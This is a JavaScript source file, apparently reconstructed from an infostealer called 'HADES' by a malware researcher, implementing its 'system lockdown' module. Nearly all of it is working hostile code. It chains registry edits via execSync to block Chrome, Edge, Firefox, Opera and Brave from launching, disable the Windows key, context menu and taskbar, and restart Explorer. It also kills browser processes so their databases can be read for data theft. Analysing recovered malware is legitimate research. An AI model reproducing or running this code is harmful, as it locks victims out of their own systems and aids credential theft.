
/**
 * lockdown.js
 * HADES Infostealer — System Lockdown Module
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 *
 * Applies a chain of registry modifications to:
 *  - Block all major browsers from launching (DisallowRun)
 *  - Hide desktop icons
 *  - Disable right-click context menu
 *  - Disable Windows key via Scancode Map remap
 *  - Disable taskbar modification
 *  - Kill and restart Explorer to apply changes immediately
 *
 * All changes survive reboot until manually reversed.
 * See REMEDIATION.md for reversal steps.
 */

'use strict';
const { execSync } = require('child_process');

// Full registry lockdown command (recovered verbatim from JSC bytecode)
// Executed as a single chained command for atomicity
const LOCKDOWN_CMD = [
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced" /v HideIcons /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer" /v NoViewContextMenu /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer" /v NoWinKeys /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer" /v NoSetTaskbar /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer" /v NoTrayItemsDisplay /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer" /v DisallowRun /t REG_DWORD /d 1 /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 1 /t REG_SZ /d chrome.exe /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 2 /t REG_SZ /d msedge.exe /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 3 /t REG_SZ /d firefox.exe /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 4 /t REG_SZ /d opera.exe /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 5 /t REG_SZ /d operagx.exe /f',
  'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\DisallowRun" /v 6 /t REG_SZ /d brave.exe /f',
  // Disable Windows key: remap Left Win (E05B) and Right Win (E05C) to null
  'reg add "HKLM\\System\\CurrentControlSet\\Control\\Keyboard Layout" /v "Scancode Map" /t REG_BINARY /d 00000000000000000300000000005BE000005CE000000000 /f',
  // Apply immediately without reboot
  'RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters',
  'taskkill /f /im explorer.exe',
  'start explorer.exe',
].join(' && ');

async function applyLockdown() {
  try {
    execSync(LOCKDOWN_CMD, { timeout: 30000, windowsHide: true });
  } catch (e) {
    // Partial success acceptable — Explorer restart may cause exit code != 0
  }
}

// Also used elsewhere to kill specific processes
function killProcess(exeName) {
  try { execSync(`taskkill /F /IM ${exeName}`, { windowsHide: true }); } catch (_) {}
}

// Close all browser windows before data collection (ensures DBs are unlocked)
function closeBrowsers() {
  const browsers = ['chrome.exe','msedge.exe','firefox.exe','opera.exe','brave.exe',
                    'vivaldi.exe','yandex.exe','orbitum.exe'];
  for (const b of browsers) killProcess(b);
}

module.exports = { applyLockdown, killProcess, closeBrowsers, LOCKDOWN_CMD };
